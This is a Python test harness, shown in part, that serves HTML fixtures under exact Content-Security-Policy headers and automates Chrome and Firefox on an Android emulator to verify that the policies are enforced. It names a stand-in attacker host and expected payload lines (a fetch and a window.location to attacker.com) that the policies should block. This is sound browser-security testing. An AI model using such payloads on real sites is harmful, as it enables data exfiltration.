"""Matrix-driven campaign. Existing fixtures, gestures and browser factories are immutable.

serve runs only against a fresh campaign database; run never launches GeckoDriver.
"""
from __future__ import annotations
import argparse
import csv
import hashlib
import json
import queue
import re
import subprocess
import sys
import threading
import time
import traceback
import urllib.request
import uuid
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import urlencode, urlsplit

ROOT = Path(__file__).resolve().parent
MATRIX = ROOT / 'review/csp_expansion_final_validation/corrected_matrix.csv'
sys.path.insert(0, str(ROOT / 'src'))
BASE = 'http://10.0.2.2:8765'
HOST = 'http://127.0.0.1:8765'
TARGET = 'https://attacker.com/report/report'
DRIVER = Path.home() / '.appium/node_modules/appium-uiautomator2-driver/node_modules/appium-chromedriver/chromedriver/win/chromedriver-win64_v156.0.8078.80.exe'

def dump(path, obj):
    path.write_text(json.dumps(obj, indent=2, default=str), encoding='utf-8')

def load_matrix():
    with MATRIX.open(encoding='utf-8-sig') as f:
        rows = list(csv.DictReader(f))
    assert len({r['configuration_id'] for r in rows}) == len(rows) == 104
    for r in rows:
        assert hashlib.sha256(Path(r['fixture_id']).read_bytes()).hexdigest() == r['fixture_hash'], r['fixture_id']
    return rows

def get(url):
    with urllib.request.urlopen(url, timeout=8) as r:
        return r.read(), dict(r.headers)

def wait(fn, seconds=15):
    end = time.monotonic() + seconds
    while time.monotonic() < end:
        value = fn()
        if value:
            return value
        time.sleep(.3)
    raise TimeoutError('Required attributed evidence did not arrive')

def adb(*args):
    p = subprocess.run(['adb', '-s', 'emulator-5554', *args], capture_output=True, text=True, timeout=25)
    if p.returncode:
        raise RuntimeError(p.stderr)
    return p.stdout

def serve(root):
    from flask import request, make_response
    from mobile_bui.server_app import create_app
    app = create_app(root / 'events.sqlite3')
    specs = {r['configuration_id']: r for r in load_matrix()}

    @app.get('/expansion/fixture/<cid>')
    def fixture(cid):
        spec = specs[cid]
        response = make_response(Path(spec['fixture_id']).read_bytes())
        response.headers['Content-Type'] = 'text/html; charset=utf-8'
        response.headers['Cache-Control'] = 'no-store'
        if spec['exact_csp_header']:
            response.headers['Content-Security-Policy'] = spec['exact_csp_header']
        return response

    @app.get('/expansion/regression/<name>')
    def regression(name):
        if name not in {'back_start.html', 'back_second.html'}:
            return '', 404
        return (ROOT / 'Regression Tests/HTML' / name).read_bytes(), {'Content-Type': 'text/html; charset=utf-8', 'Cache-Control': 'no-store'}

    @app.after_request
    def campaign_header(response):
        cid = request.args.get('configuration_id')
        if request.path == '/mobile-experiments/page' and cid in specs:
            response.headers['Content-Security-Policy'] = specs[cid]['exact_csp_header']
        # Response observation is separate from source hash and preserves existing substitutions.
        if request.path.startswith(('/expansion/', '/render/', '/mobile-experiments/page')):
            with (root / 'delivered_responses.jsonl').open('a', encoding='utf-8') as f:
                f.write(json.dumps(dict(url=request.url, method=request.method,
                    headers=dict(response.headers), delivered_html_sha256=hashlib.sha256(response.get_data()).hexdigest())) + '\n')
        return response
    app.run(host='0.0.0.0', port=8765, threaded=True, use_reloader=False)

class CDP:
    """Independent event stream; never changes CSP or page script execution."""
    def __init__(self, ws):
        import websocket
        self.sock = websocket.create_connection(ws, timeout=3, suppress_origin=True)
        self.events = []
        self.replies = {}
        self.counter = 0
        self.closed = False
        self.thread = threading.Thread(target=self.read, daemon=True)
        self.thread.start()
        for domain in ['Page', 'Network', 'Log', 'Runtime']:
            self.call(domain + '.enable')
    def read(self):
        while not self.closed:
            try:
                data = json.loads(self.sock.recv())
                if 'id' in data:
                    self.replies[data['id']] = data
                else:
                    self.events.append(data)
            except Exception as e:
                if 'timed out' not in str(e).lower():
                    return
    def call(self, method, params=None):
        self.counter += 1
        n = self.counter
        self.sock.send(json.dumps(dict(id=n, method=method, params=params or {})))
        reply = wait(lambda: self.replies.pop(n, None), 8)
        if 'error' in reply:
            raise RuntimeError(str(reply))
        return reply.get('result', {})
    def close(self):
        self.closed = True
        self.sock.close()

def witness(events, frame):
    return [e['params'] for e in events if e.get('method') == 'Page.frameRequestedNavigation'
            and e['params'].get('frameId') == frame and e['params'].get('url') == TARGET
            and e['params'].get('reason') == 'scriptInitiated'
            and bool(e['params'].get('disposition'))]

def data_verdict(positive, loaded, verified, script_blocks, nav):
    if positive:
        if nav and not script_blocks:
            return 'PASS'
        if loaded and verified and script_blocks:
            return 'FAIL'
    else:
        if nav:
            return 'FAIL'
        if loaded and verified and script_blocks:
            return 'PASS'
    return 'INCONCLUSIVE'

def connection_verdict(allow, executed, block, arrived):
    if not executed:
        return 'INCONCLUSIVE'
    if allow:
        return 'PASS' if arrived and not block else 'FAIL' if block else 'INCONCLUSIVE'
    return 'FAIL' if arrived else 'PASS' if block else 'INCONCLUSIVE'

def safe_existing_tab_candidate(nodes, title):
    """Validate the existing helper's first choice; do not remap its selection."""
    matches=[n for n in nodes if title in (n.get('text','')+' '+n.get('content-desc',''))]
    matches.sort(key=lambda n:0 if n.get('text')==title else 1)
    if not matches:
        return False
    chosen=matches[0]
    return not chosen.get('content-desc','').lower().startswith('close tab') and not (
        chosen.get('resource-id','').endswith('/action_button') and 'close' in chosen.get('content-desc','').lower())

def firefox_tab_cards(tree, title):
    """Exact non-button title -> clickable collection-item parent, never Close.

    Firefox Compose exposes no resource ID on these cards. Missing/off-screen
    titles return no candidate so choose_tab retains its existing scroll loop.
    """
    import xml.etree.ElementTree as ET
    def bounds(node):
        values=list(map(int,re.findall(r'\d+',node.get('bounds',''))))
        return values if len(values)==4 else None
    matches=[]
    for card in tree.iter():
        if not (card.get('package')=='org.mozilla.firefox' and card.get('class')=='android.view.View'
                and card.get('clickable')=='true' and card.get('checkable')=='true'
                and card.get('is-collection-item')=='true' and card.get('enabled')=='true'
                and card.get('displayed')=='true'):
            continue
        # Exclude the entire close-button subtree when identifying the title.
        def title_in(node):
            if node.get('class')=='android.widget.Button' or node.get('content-desc','').lower().startswith('close tab'):
                return False
            return node.get('text')==title or node.get('content-desc')==title or any(title_in(c) for c in node)
        if not title_in(card):continue
        box=bounds(card)
        if not box or box[2]<=box[0] or box[3]<=box[1]:continue
        x,y=(box[0]+box[2])//2,(box[1]+box[3])//2
        close_boxes=[bounds(n) for n in card.iter() if n.get('content-desc','').lower().startswith('close tab')]
        if any(b and b[0]<=x<=b[2] and b[1]<=y<=b[3] for b in close_boxes):continue
        matches.append(card)
    return matches

def chrome_session():
    from mobile_bui.driver_factory import create_chrome_driver
    from mobile_bui.contexts import switch_to_chromium
    from browser_final import Browser
    assert DRIVER.is_file(), 'Existing matching ChromeDriver missing; downloads prohibited'
    adb('shell', 'am', 'start', '-n', 'com.android.chrome/com.google.android.apps.chrome.Main')
    browser = Browser.__new__(Browser)
    browser.browser = 'chrome'; browser.device = 'emulator-5554'; browser.rec = None
    browser.d = create_chrome_driver('http://127.0.0.1:4723', 'emulator-5554', attach_running=True,
                                     chromedriver_executable=str(DRIVER))
    browser.chrome = switch_to_chromium(browser.d)
    browser.d.set_page_load_timeout(20)
    return browser

def existing_tap(browser, out, resource):
    # Accessibility sometimes lags the document after a tab closes. Poll the same
    # snapshot/selector; never substitute coordinates, selectors or another gesture.
    for attempt in range(15):
        try:
            return browser.tap(out, resource, name='before_tap_'+str(attempt))
        except RuntimeError as e:
            if 'found 0' not in str(e) or attempt == 14:
                raise
            time.sleep(1)

def content_case(browser, spec, out, port):
    from selenium.webdriver.common.by import By
    from browser_final import DOC, POPUP
    from csp_completion import probe_inline
    d = browser.d; cid = spec['configuration_id']; policy = spec['policy_id']; run = uuid.uuid4().hex
    result = dict(configuration_id=cid, policy_id=policy, browser='chrome', status='INCONCLUSIVE',
                  fixture_sha256=spec['fixture_hash'], exact_csp_header=spec['exact_csp_header'], run_id=run)
    action = spec['existing_interaction']; path = Path(spec['fixture_id'])
    url = BASE + '/expansion/fixture/' + cid
    if policy.startswith('L'):
        url = BASE + '/render/sep_134?' + urlencode(dict(adapt='mobile', csp=spec['exact_csp_header'], run_id=run, case_id=cid, bf=1))
    if policy == 'B0':
        url = BASE + '/expansion/regression/back_start.html'
    raw, headers = get(url.replace(BASE, HOST))
    assert headers.get('Content-Security-Policy', '') == spec['exact_csp_header'], 'Wrong host CSP delivery'
    result.update(url=url, delivered_html_sha256=hashlib.sha256(raw).hexdigest(), delivered_response_headers=headers)
    cdp = None
    home = d.current_window_handle
    initial_handles = set(d.window_handles)
    try:
        d.get(url)
        targets = json.loads(get('http://127.0.0.1:' + port + '/json/list')[0])
        target = next(t for t in targets if t.get('type') == 'page' and t.get('url') == url)
        cdp = CDP(target['webSocketDebuggerUrl'])
        # Subscribe before reload to capture actual browser response headers as well as navigation.
        cdp.call('Page.reload', {'ignoreCache': True})
        wait(lambda: d.execute_script('return document.readyState') == 'complete')
        time.sleep(.5)
        # Read-only accessibility instrumentation, not focus/click injection.
        # Chrome can delay exposing native web nodes after returning from the tab tray.
        cdp.call('Accessibility.enable')
        result['accessibility_tree'] = cdp.call('Accessibility.getFullAXTree')
        result['user_agent'] = d.execute_script('return navigator.userAgent')
        result['before'] = json.loads(d.execute_script('return ' + DOC))
        browser_headers = [e['params']['response'] for e in cdp.events if e.get('method') == 'Network.responseReceived'
                           and e['params'].get('type') == 'Document' and e['params']['response']['url'] == url]
        result['browser_document_responses'] = browser_headers
        assert browser_headers, 'No actual browser document response captured'
        actual = {k.lower(): v for k, v in browser_headers[-1]['headers'].items()}.get('content-security-policy', '')
        assert actual == spec['exact_csp_header'], 'Wrong actual browser CSP header'
        result['browser_delivered_policy_verified'] = True
        if policy == 'B0':
            before = probe_inline(d)
            d.find_element(By.CSS_SELECTOR, '#go-page-2').click()
            wait(lambda: d.current_url.endswith('/back_second.html'))
            adb('shell', 'input', 'keyevent', '4')
            wait(lambda: d.current_url == url)
            after = probe_inline(d)
            result.update(before_probe=before, after_probe=after,
                          status='PASS' if before['blocked'] and after['blocked'] else 'FAIL' if after['executed'] else 'INCONCLUSIVE')
            return result
        if policy == 'J0':
            d.get_log('browser')
            existing_tap(browser, out, 'target-link')
            logs = d.get_log('browser'); result['browser_logs'] = logs
            blocks = [e for e in logs if 'javascript' in e.get('message', '').lower() and 'script-src' in e.get('message', '')]
            result['status'] = 'PASS' if blocks else 'INCONCLUSIVE'
            return result
        if policy.startswith('D'):
            d.execute_script("const f=document.createElement('iframe');f.name='altFrame';f.id='altFrame';document.body.appendChild(f);document.querySelector('#a1').target='altFrame';")
            tree = cdp.call('Page.getFrameTree')['frameTree']
            frame = next(x['frame']['id'] for x in tree.get('childFrames', []) if x['frame'].get('name') == 'altFrame')
            result['data_frame_id'] = frame
        else:
            wait(lambda: d.find_element(By.CSS_SELECTOR, '#a1').get_attribute('href').startswith('blob:'))
        href = d.find_element(By.CSS_SELECTOR, '#a1').get_attribute('href'); result['href'] = href
        if action == 'popup':
            d.execute_script("const s=document.createElement('script');s.nonce='123';s.textContent=arguments[0];document.head.appendChild(s)", POPUP)
        d.get_log('browser'); interaction_offset = len(cdp.events)
        result['gesture'] = existing_tap(browser, out, 'a1')
        time.sleep(1)
        doc = None
        if action == 'named_iframe':
            d.switch_to.frame(d.find_element(By.CSS_SELECTOR, '#altFrame'))
            try:
                doc = json.loads(d.execute_script('return ' + DOC))
            finally:
                d.switch_to.default_content()
        else:
            wait(lambda: any(h != home for h in d.window_handles), 10)
            for h in d.window_handles:
                if h == home: continue
                d.switch_to.window(h)
                candidate = json.loads(d.execute_script('return ' + DOC))
                if candidate['url'] == href: doc = candidate; break
        logs = d.get_log('browser'); result.update(child_document=doc, browser_logs=logs)
        # Chrome browser log diagnostics contain the exact child URL and enforced directive.
        child_logs = [e for e in logs if href in e.get('message', '') and e.get('source') == 'security']
        script_blocks = [e for e in child_logs if 'inline script' in e['message'].lower()
                         and ('script-src' in e['message'] or 'default-src' in e['message'])]
        connect_blocks = [e for e in child_logs if ('connect-src' in e['message'] or 'default-src' in e['message']) and ('Connecting to' in e['message'] or 'connect' in e['message'].lower())]
        result.update(attributed_child_security_logs=child_logs, script_blocks=script_blocks, connect_blocks=connect_blocks)
        expected = "window.location='https://attacker.com/report/report'" if policy.startswith('D') else "fetch('https://attacker.com/report/report')"
        loaded = bool(doc and doc['url'] == href and doc['ready'] == 'complete')
        verified = loaded and doc.get('scripts') == [dict(text=expected, nonce='123' if policy.startswith('N') else '')]
        result.update(exact_child_loaded=loaded, original_payload_verified=verified)
        if policy.startswith('D'):
            nav = witness(cdp.events[interaction_offset:], frame)
            result['execution_witness'] = nav
            result['status'] = data_verdict(policy in {'D4','D5','D7','D9','D11'}, loaded, verified, script_blocks, nav)
        elif policy.startswith('L'):
            events = json.loads(get(HOST + '/api/events?' + urlencode(dict(run_id=run, case_id=cid)))[0])
            reports = [e for e in events if e['event_type'] == 'report']
            payload = doc.get('scripts', []) if doc else []
            executed = loaded and doc.get('script_executed') is True and len(payload) == 1 and '/report/report?run_id=' + run in payload[0]['text']
            result.update(collector_events=events, payload_executed=executed)
            result['status'] = connection_verdict(policy in {'L1','L2','L4','L5'}, executed, connect_blocks, reports)
        else:
            blocked = policy in {'N1','E0','E1','E3','E5','E6','E9'}
            if blocked:
                result['status'] = 'PASS' if verified and script_blocks else 'FAIL' if verified and connect_blocks else 'INCONCLUSIVE'
            else:
                result['status'] = 'PASS' if verified and connect_blocks else 'FAIL' if verified and script_blocks else 'INCONCLUSIVE'
        return result
    finally:
        dump(out / 'partial_observation.json', result)
        if cdp:
            dump(out / 'cdp_events.json', cdp.events); cdp.close()
        try:
            d.switch_to.default_content()
            for h in list(d.window_handles):
                if h not in initial_handles: d.switch_to.window(h); d.close()
            d.switch_to.window(home)
        except Exception:
            pass

def mobile_case(d, spec, out):
    """Same existing native procedures; only the policy-aware observations differ."""
    if spec['configuration_id']=='firefox_M_tab_switch_M4':
        # M4 requires explicit PAGE/TRAY transitions, not the generic tray matcher.
        from firefox_m4_native import run_once
        return run_once(out.parent.parent,driver=d,evidence_dir=out)
    import run_mobile_interactions as m
    cid = spec['configuration_id']; browser = spec['browser']; policy = spec['exact_csp_header']
    run = uuid.uuid4().hex; experiment = spec['existing_interaction']
    url = BASE + m.PAGE + '?' + urlencode(dict(run_id=run, case_id=experiment, configuration_id=cid))
    def records(case=experiment):
        return json.loads(get(HOST + '/api/events?' + urlencode(dict(run_id=run, case_id=case)))[0])
    def observation(doc):
        data = records(); events = [e for e in m.browser_events(data) if e['documentId'] == doc]
        responses = [json.loads(e['body_text']) for e in data if e['event_type'] == 'mobile_response'
                     and e['method'] == 'GET' and json.loads(e['body_text']).get('document_id') == doc]
        return dict(document_id=doc, response_csp_header=responses[-1]['response_headers'].get('Content-Security-Policy') if responses else None,
                    nonce_ran=any(e['type']=='nonce-start' for e in events),
                    header_checked=any(e['type']=='header' and e.get('csp')==policy for e in events),
                    violations=[e for e in events if e['type']=='violation' and e.get('effectiveDirective')=='connect-src'
                                and e.get('disposition')=='enforce' and urlsplit(e.get('blockedURI','')).path==m.BLOCKED
                                and e.get('documentURI')==url and m.normalize(e.get('originalPolicy',''))==m.normalize(policy)],
                    arrivals=[e for e in data if e['event_type']=='mobile_blocked'],
                    resolved=any(e['type']=='request-resolved' for e in events), events=events)
    allow = spec['policy_id']=='M1'
    def ready(o):
        return o['response_csp_header']==policy and o['nonce_ran'] and o['header_checked'] and (
            bool(o['arrivals']) and o['resolved'] if allow else bool(o['violations']))
    m.address(d, browser, url)
    initial = wait(lambda: next((e for e in m.browser_events(records()) if e['type']=='nonce-start'), None), 20)
    before = wait(lambda: (o if ready(o:=observation(initial['documentId'])) else None), 12)
    dump(out/'mobile_baseline.json',dict(configuration_id=cid,browser=browser,run_id=run,url=url,
         before=before,exact_csp_header=policy,fixture_sha256=spec['fixture_hash'],
         browser_delivered_policy_verified=before['header_checked'],user_agent=initial['userAgent']))
    m.snap(d, out, 'before')
    latest = max(e['id'] for e in records())
    interaction = False; reload_verified = None
    if experiment=='pull_refresh':
        import re
        views=wait(lambda:[n for n in m.nodes(d) if n.get('class')=='android.webkit.WebView'], 15)
        x1,y1,x2,y2=map(int,re.findall(r'\d+',views[0].get('bounds')))
        start=[(x1+x2)//2,y1+150]; end=[(x1+x2)//2,min(y2-150,y1+1300)]
        dump(out/'gesture.json',dict(start=start,end=end,duration_ms=900))
        m.touch(d,*start,end);time.sleep(2)
        newdocs=[json.loads(e['body_text'])['document_id'] for e in records() if e['event_type']=='mobile_response' and e['method']=='GET' and e['id']>latest]
        interaction=bool(newdocs and newdocs[-1]!=before['document_id']);reload_verified=interaction
    else:
        title='MOBILE tab_switch '+run[:8];second='MOBILE second_tab '+run[:8]
        m.tray(d,browser,out,'tray_before_new')
        m.pick(d,lambda n:any(m.text_is(n,t) for t in ['New tab','Add tab']) or n.get('resource-id','').endswith(('/new_tab_button','/new_tab_view')))
        if browser=='firefox' and spec['policy_id']=='M4':m.snap(d,out,'after_new_tab')
        m.address(d,browser,BASE+m.PAGE+'?'+urlencode(dict(run_id=run,case_id='second_tab',configuration_id=cid)))
        wait(lambda:m.browser_events(records('second_tab')))
        if browser=='firefox' and spec['policy_id']=='M4':m.snap(d,out,'after_second_navigation')
        for label,name in [(title,'original_mid'),(second,'second_selected'),(title,'original_return')]:
            m.tray(d,browser,out,'tray_'+name)
            if browser=='firefox' and spec['policy_id']=='M4':
                m.choose_tab(d,label,out,name,card_locator=firefox_tab_cards)
                wait(lambda:any(n.get('class')=='android.webkit.WebView' and n.get('text')==label for n in m.nodes(d)),8)
                m.snap(d,out,name+'_verified')
            else:
                if not safe_existing_tab_candidate(m.nodes(d),label):
                    raise RuntimeError('Existing tab selector has no visible safe title candidate; refused absent/close-button target')
                m.choose_tab(d,label,out,name)
            # Wait for the selected page's existing native toolbar before the next
            # tray command; do not add another tap or choose a substitute node.
            wait(lambda:any(n.get('resource-id')=='com.android.chrome:id/tab_switcher_button'
                            if browser=='chrome' else 'TabCounter' in n.get('resource-id','')
                            or n.get('content-desc','').startswith('Non-private Tabs Open')
                            for n in m.nodes(d)),8)
        interaction=True
    offset=max(e['id'] for e in records())
    m.pick(d,lambda n:n.get('resource-id')=='mobile-probe')
    probe=wait(lambda:next((e for e in reversed(m.browser_events(records())) if e['type']=='probe' and e.get('reason')=='native-probe-button' and e['event_id']>offset),None))
    def after_ready():
        o=observation(probe['documentId'])
        fresh=any(e['event_id']>offset and e['type']==('request-resolved' if allow else 'violation') for e in o['events'])
        return o if ready(o) and fresh else None
    after=wait(after_ready)
    verdicts=[connection_verdict(allow,o['nonce_ran'],o['violations'],o['arrivals']) for o in [before,after]]
    status='PASS' if interaction and verdicts==['PASS','PASS'] else 'FAIL' if 'FAIL' in verdicts else 'INCONCLUSIVE'
    if experiment=='tab_switch' and before['document_id']!=after['document_id']:status='INCONCLUSIVE'
    m.snap(d,out,'after')
    dump(out/'server_events.json',records())
    delivered=[json.loads(line) for line in (out.parent.parent/'delivered_responses.jsonl').read_text().splitlines() if run in line]
    return dict(configuration_id=cid,status=status,browser=browser,run_id=run,before=before,after=after,
                user_agent=initial['userAgent'],browser_delivered_policy_verified=before['header_checked'] and after['header_checked'],
                real_reload_verified=reload_verified,document_preserved=before['document_id']==after['document_id'],
                exact_csp_header=policy,fixture_sha256=spec['fixture_hash'],delivered_responses=delivered)

def report(root):
    rows=load_matrix(); observed={};attempts=[]
    for p in sorted((root/'trials').glob('*/result.json'),key=lambda p:p.stat().st_mtime):
        r=json.loads(p.read_text());r['evidence_path']=str(p);observed[r['configuration_id']]=r;attempts.append(r)
    updated=[]
    for spec in rows:
        cid=spec['configuration_id'];r=observed.get(cid,{})
        blocked=spec['browser']=='firefox' and not spec['policy_id'].startswith('M')
        status=r.get('status','SKIPPED' if blocked else 'NOT_RUN')
        historical=spec['count_as_completed_csp']=='true'
        updated.append(dict(spec,review_status_before_execution=spec['current_status'],
                            pre_execution_evidence_assessment=spec['measurement_evidence_status'],
                            observed_evidence_status='BROWSER_ENFORCEMENT_VERIFIED' if status=='PASS' else 'EXECUTION_INCONCLUSIVE' if r else 'NO_EXECUTION_THIS_CAMPAIGN',
                            current_status='EXECUTED_'+status if r else 'SKIPPED_PROFILE_ATTACHMENT' if blocked else 'NOT_RUN',
                            historical_measurement_valid=str(historical).lower(),
                            count_as_completed_csp=str(historical or status=='PASS').lower(),
                            measurement_category='newly_executed_valid_csp' if status=='PASS' and not historical else 'valid_existing_csp' if historical else 'unresolved_csp_configuration',
                            requires_execution_evidence_fix='false' if r.get('execution_witness') else spec['requires_execution_evidence_fix'],
                            execution_status=status,
                            execution_reason=r.get('reason','No preserving Firefox content endpoint; prohibited Gecko startup not invoked' if blocked else ''),
                            evidence_path=r.get('evidence_path',''),execution_witness_verified=bool(r.get('execution_witness'))))
    historical={r['configuration_id'] for r in rows if r['count_as_completed_csp']=='true'}
    passes={cid for cid,r in observed.items() if r['status']=='PASS'}
    preflight=json.loads((root/'preflight.json').read_text()) if (root/'preflight.json').exists() else {}
    versions={b: (re.search(r'versionName=([^\s]+)',preflight.get(b,{}).get('stdout','')).group(1)
                  if re.search(r'versionName=([^\s]+)',preflight.get(b,{}).get('stdout','')) else None) for b in ['chrome','firefox']}
    summary=dict(root=str(root),historical_configurations=len(historical),newly_attempted_configurations=len(observed),
                 historical_selected_final_configurations=sum(r.get('original_current_status')=='EXISTING_FINAL_VALID' for r in rows),
                 historical_adapted_configurations=sum(r.get('original_current_status')=='EXISTING_PRIOR_ADAPTED_VALID' for r in rows),
                 new_configurations_executed=len(set(observed)-historical),historical_configurations_rerun=len(set(observed)&historical),
                 raw_trial_attempts=len(attempts),current_run_unique_passes=len(passes),
                 newly_added_valid_configurations=len(passes-historical),valid_completed_csp_measurements=len(historical|passes),
                 browser_counts={b:{s:sum(r['execution_status']==s and r['browser']==b for r in updated)
                                    for s in ['PASS','FAIL','INCONCLUSIVE','SKIPPED','NOT_RUN']} for b in ['chrome','firefox']},
                 raw_attempt_status_counts=dict(__import__('collections').Counter(r['status'] for r in attempts)),
                 actual_tested_distinct_header_strings=len({r['exact_csp_header'] for r in observed.values() if r.get('browser_delivered_policy_verified') and r.get('exact_csp_header')}),
                 positive_data_cases=[dict(configuration_id=r['configuration_id'],status=r['execution_status'],witness=r['execution_witness_verified']) for r in updated if r['policy_id'] in {'D4','D5','D7','D9','D11'}],
                 firefox_content_profile_preserved='Content attachment not attempted: no Marionette listener, Android connect-existing rejects attachment. No clearing path invoked.',
                 observed_user_agents=sorted({r['user_agent'] for r in observed.values() if r.get('user_agent')}),
                 browser_versions=versions,preflight_evidence=str(root/'preflight.json'),
                 origin_adaptation='Use configured creator origin http://10.0.2.2:8765. Earlier focused originals used port 8769; regression campaign used port 8767. Existing local collector remains port 8765. Original payload URLs/schemes and source HTML bytes are unchanged. New /expansion routes select exact matrix headers; local /render and mobile routes retain existing substitutions.',
                 implementation='csp_expansion.py; existing Chrome factory and browser/native helper procedures reused; installed ChromeDriver explicitly selected to prevent downloads; read-only CDP and bounded native-node readiness waits added.')
    dump(root/'execution_summary.json',summary)
    with (root/'execution_matrix.csv').open('w',encoding='utf-8-sig',newline='') as f:
        w=csv.DictWriter(f,fieldnames=list(updated[0]));w.writeheader();w.writerows(updated)
    table=['| Browser | PASS | FAIL | INCONCLUSIVE | SKIPPED | NOT_RUN |','|---|---:|---:|---:|---:|---:|']
    for b,counts in summary['browser_counts'].items():table.append('| '+b+' | '+' | '.join(str(counts[s]) for s in ['PASS','FAIL','INCONCLUSIVE','SKIPPED','NOT_RUN'])+' |')
    text='\n'.join(['# CSP expansion execution', '',
        '`measurement_evidence_status` is the original pre-execution assessment copied from corrected_matrix.csv; it is retained for provenance and does not describe the subsequent execution. Use `observed_evidence_status`, `execution_status` and the linked raw evidence for current observations. `pre_execution_evidence_assessment` explicitly names the retained assessment.', '',
        f'**Valid completed CSP configurations after this campaign: {len(historical|passes)}.** This is the union of 20 evidenced historical configurations and {len(passes-historical)} newly evidenced configurations. Repeated trials and historical reruns add no unique configurations.', '',
        f'Campaign: `{root}`. Installed/used versions: Chrome {versions["chrome"]}; Firefox {versions["firefox"]}. Appium 3.9.0 and the installed matching ChromeDriver were reused; no downloads or updates.', '',
        *table,'',f'Unique configurations attempted this campaign: {len(observed)} ({summary["new_configurations_executed"]} new configurations and {summary["historical_configurations_rerun"]} historical reruns). Raw attempts: {len(attempts)}; all earlier inconclusive attempts remain in separate UUID directories. Distinct nonempty HTTP CSP strings delivered and browser-verified: {summary["actual_tested_distinct_header_strings"]}.', '',
        '## Implementation and measurement evidence','',
        '- `bui_test/csp_expansion.py` reads the corrected 104-row matrix, validates source hashes, serves exact headers into a fresh campaign database, reuses existing Browser/ADB and native mobile helpers, and writes policy-aware results. Six focused evidence/oracle/safety unit tests pass.',
        '- Chrome data positives require the named iframe ID, exact destination, scriptInitiated reason and disposition from Page.frameRequestedNavigation. All events are captured before the existing tap; no marker or navigation script was injected into the fixture.',
        '- Blob denials require exact loaded payload and attributed script/connect CSP blocks. Local allow controls require actual run/case-attributed collector delivery. Mobile tests require real reload or preserved document identity plus before/after attributed policy evidence and fresh post-interaction observations.',
        '- Initial locator errors, delayed accessibility trees and a tab-tray state failure stopped the affected batches for diagnosis. Fresh no-reset attachments, bounded read-only readiness waits and existing controls were used for retries; no substitute coordinates or gestures were introduced. Raw failed attempts remain visible.',
        '- A failed Firefox M3 trial exposed the existing helper matching a clipped title through its Close tab control; the trial was not counted. The wrapper now refuses absent/close-button candidates before calling the unmodified helper. It does not remap the selector or add a gesture. M3 subsequently passed; M4 remains inconclusive because the guard refused an unsafe candidate, including on its isolated retry. Saved intermediate views confirm actual original/second/original page selection for every passing tab-switch trial.',
        '- Chrome JavaScript URL row remains inconclusive when the existing native target-link node cannot be located. Its earlier CSP measurement remains historical evidence; this campaign does not claim it passed.', '',
        '## Ten positive sep_100 configurations','',
        '| Configuration | Current result | Script-initiated witness |','|---|---|---|',
        *['| '+r['configuration_id']+' | '+r['status']+' | '+str(r['witness'])+' |' for r in summary['positive_data_cases']], '',
        'D11 Chrome records both the script-initiated HTTPS navigation request and the subsequent frame-src data: denial, with no inline-script denial. External arrival is not used as execution evidence. Firefox positives remain without a verified execution witness because content attachment was skipped.', '',
        '## Firefox preservation and remaining limits','',
        'Firefox native tests use only UiAutomator2 with noReset=true, autoLaunch=false, dontStopAppOnReset=true and shouldTerminateApp=false. The original refresh preference was inspected read-only and found true. The first gesture did not establish reload and remained inconclusive; its successful repeat did not add a configuration.',
        'No Marionette listener was found in device TCP/TCP6 preflight. Installed custom GeckoDriver rejects Android connect-existing; its default path clears application data. Neither path was invoked. All 42 Firefox content rows remain SKIPPED, including the five positive data rows requiring execution evidence. No speculative fresh-profile startup was attempted.',
        'Profile index/directory and no-clear checks are stored in firefox_preservation_before.json and preservation_after.json. Native preservation does not establish content-automation readiness.', '',
        '## Delivery and origin provenance','',summary['origin_adaptation'],
        'Each content result stores the source fixture hash, actual delivered HTML hash, host header capture, actual CDP document response and browser version/UA. Mobile delivered response hashes include existing title/document-ID substitutions; HEAD responses correctly have empty bodies. Query tracking remains the existing run/case/bf mechanism. These delivered variants are not extra unique configurations.', '',
        '## Artifacts','',
        '- execution_matrix.csv: all 104 rows, historical validity, current result and evidence path. A historical row may remain valid while its current rerun is inconclusive or skipped.',
        '- execution_summary.json: unique counts, raw-attempt counts, version evidence and witness status.',
        '- trials/<configuration>__<UUID>/: immutable individual results, screenshots/XML, CDP streams and collector observations.',
        '- delivered_responses.jsonl, events.sqlite3 and appium.log: campaign-only header/body-hash, server-event and automation records.',
        '- preservation_before.json / preservation_after.json: protected source integrity and Firefox profile identity checks. Existing result directories and raw records were not used as output destinations.', '',
        'No original fixture, original BUIzz source, existing interaction helper, Chrome factory or Appium configuration was edited. No browser/profile clearing, reinstall, update, emulator reset or commit was performed.'])
    (root/'execution_report.md').write_text(text,encoding='utf-8')
    review=ROOT/'review/csp_expansion_final_validation/execution_report.md'
    if not review.exists():
        review.write_text(text,encoding='utf-8')
    else:
        # Only replace this campaign's convenience copy; never another campaign's report.
        if str(root) in review.read_text(encoding='utf-8'):review.write_text(text,encoding='utf-8')
    return summary

def run(root, browser_name, stage, only=None):
    specs=[r for r in load_matrix() if r['browser']==browser_name]
    # Failed infrastructure attempts remain immutable; only an evidenced PASS suppresses a retry.
    existing={json.loads(p.read_text())['configuration_id'] for p in (root/'trials').glob('*/result.json')
              if json.loads(p.read_text()).get('status')=='PASS'}
    smoke_ids={'chrome_D_named_iframe_D0','chrome_D_named_iframe_D4','chrome_E_anchor_E1',
               'chrome_L_anchor_L0','chrome_L_anchor_L1','chrome_M_pull_refresh_M0','chrome_M_tab_switch_M0',
               'firefox_M_pull_refresh_M0','firefox_M_tab_switch_M0'}
    if stage=='smoke':specs=[r for r in specs if r['configuration_id'] in smoke_ids]
    if only:
        assert set(only)<={r['configuration_id'] for r in specs}, 'Unknown or inapplicable matrix IDs'
        specs=[r for r in specs if r['configuration_id'] in only]
    if browser_name=='firefox':specs=[r for r in specs if r['policy_id'].startswith('M')]
    browser=None;d=None;port=None
    try:
        if browser_name=='chrome':
            browser=chrome_session();d=browser.d
            port=adb('forward','tcp:0','localabstract:chrome_devtools_remote').strip()
            dump(root/('chrome_session_'+uuid.uuid4().hex[:8]+'.json'),dict(capabilities=d.capabilities,forwarded_cdp_port=port,driver_path=str(DRIVER)))
        else:
            import run_mobile_interactions as m
            d=m.session('firefox')
            assert d.capabilities.get('noReset') is True or d.capabilities.get('appium:noReset') is True
            d.activate_app(m.PACKAGES['firefox'])
            dump(root/('firefox_native_session_'+uuid.uuid4().hex[:8]+'.json'),dict(capabilities=d.capabilities))
            settings_dir=root/('firefox_settings_'+uuid.uuid4().hex[:8]);settings_dir.mkdir()
            setting=m.ptr_setting(d,settings_dir)
